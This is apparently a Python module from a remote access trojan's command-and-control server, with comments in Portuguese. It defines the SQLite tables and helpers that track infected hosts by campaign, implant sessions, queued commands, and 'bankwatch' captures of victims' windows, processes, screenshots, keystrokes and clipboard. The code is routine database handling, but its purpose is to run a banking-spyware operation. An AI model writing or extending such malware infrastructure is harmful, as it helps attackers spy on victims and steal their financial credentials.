"""SQLite — schema adaptado do init.sql do NukeRat (hosts/listeners/
terminal), com campanha do rat-dv e artefatos do bankwatch."""

import sqlite3
import threading
import time

_DB = "data/ratdv.db"
_lock = threading.Lock()
_conn: sqlite3.Connection | None = None

SCHEMA = """
CREATE TABLE IF NOT EXISTS hosts (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    campaign TEXT NOT NULL,
    hw TEXT NOT NULL UNIQUE,
    host TEXT NOT NULL,
    user TEXT NOT NULL,
    first_seen DATETIME DEFAULT CURRENT_TIMESTAMP,
    last_seen DATETIME DEFAULT CURRENT_TIMESTAMP
);

CREATE TABLE IF NOT EXISTS sessions (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    host_id INTEGER NOT NULL REFERENCES hosts(id),
    peer TEXT NOT NULL,
    connected_at DATETIME DEFAULT CURRENT_TIMESTAMP,
    disconnected_at DATETIME
);

CREATE TABLE IF NOT EXISTS events (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    host_id INTEGER NOT NULL REFERENCES hosts(id),
    kind TEXT NOT NULL,          -- bankwatch: window/process/shot/keys/clip
    data TEXT NOT NULL,          -- json
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
);

CREATE TABLE IF NOT EXISTS tasks (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    host_id INTEGER NOT NULL REFERENCES hosts(id),
    command TEXT NOT NULL,       -- quadro cru (CMD|args)
    status TEXT NOT NULL DEFAULT 'pending',  -- pending/sent/done
    result TEXT,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
    completed_at DATETIME
);
"""


def init() -> None:
    import os
    os.makedirs("data", exist_ok=True)
    global _conn
    _conn = sqlite3.connect(_DB, check_same_thread=False)
    _conn.row_factory = sqlite3.Row
    with _lock:
        _conn.executescript(SCHEMA)
        _conn.commit()


def q(sql: str, params: tuple = ()) -> list[sqlite3.Row]:
    """Consulta SELECT."""
    with _lock:
        cur = _conn.execute(sql, params)
        return cur.fetchall()


def ex(sql: str, params: tuple = ()) -> int:
    """Executa INSERT/UPDATE, retorna lastrowid."""
    with _lock:
        cur = _conn.execute(sql, params)
        _conn.commit()
        return cur.lastrowid


def upsert_host(campaign: str, hw: str, host: str, user: str) -> int:
    """Registro do implant (B1): cria ou atualiza last_seen."""
    row = q("SELECT id FROM hosts WHERE hw=?", (hw,))
    if row:
        host_id = row[0]["id"]
        ex("UPDATE hosts SET last_seen=CURRENT_TIMESTAMP, host=?, user=?, "
           "campaign=? WHERE id=?", (host, user, campaign, host_id))
    else:
        host_id = ex("INSERT INTO hosts (campaign, hw, host, user) "
                     "VALUES (?,?,?,?)", (campaign, hw, host, user))
    return host_id


def new_session(host_id: int, peer: str) -> int:
    return ex("INSERT INTO sessions (host_id, peer) VALUES (?,?)",
              (host_id, peer))


def close_session(session_id: int) -> None:
    ex("UPDATE sessions SET disconnected_at=CURRENT_TIMESTAMP WHERE id=?",
       (session_id,))
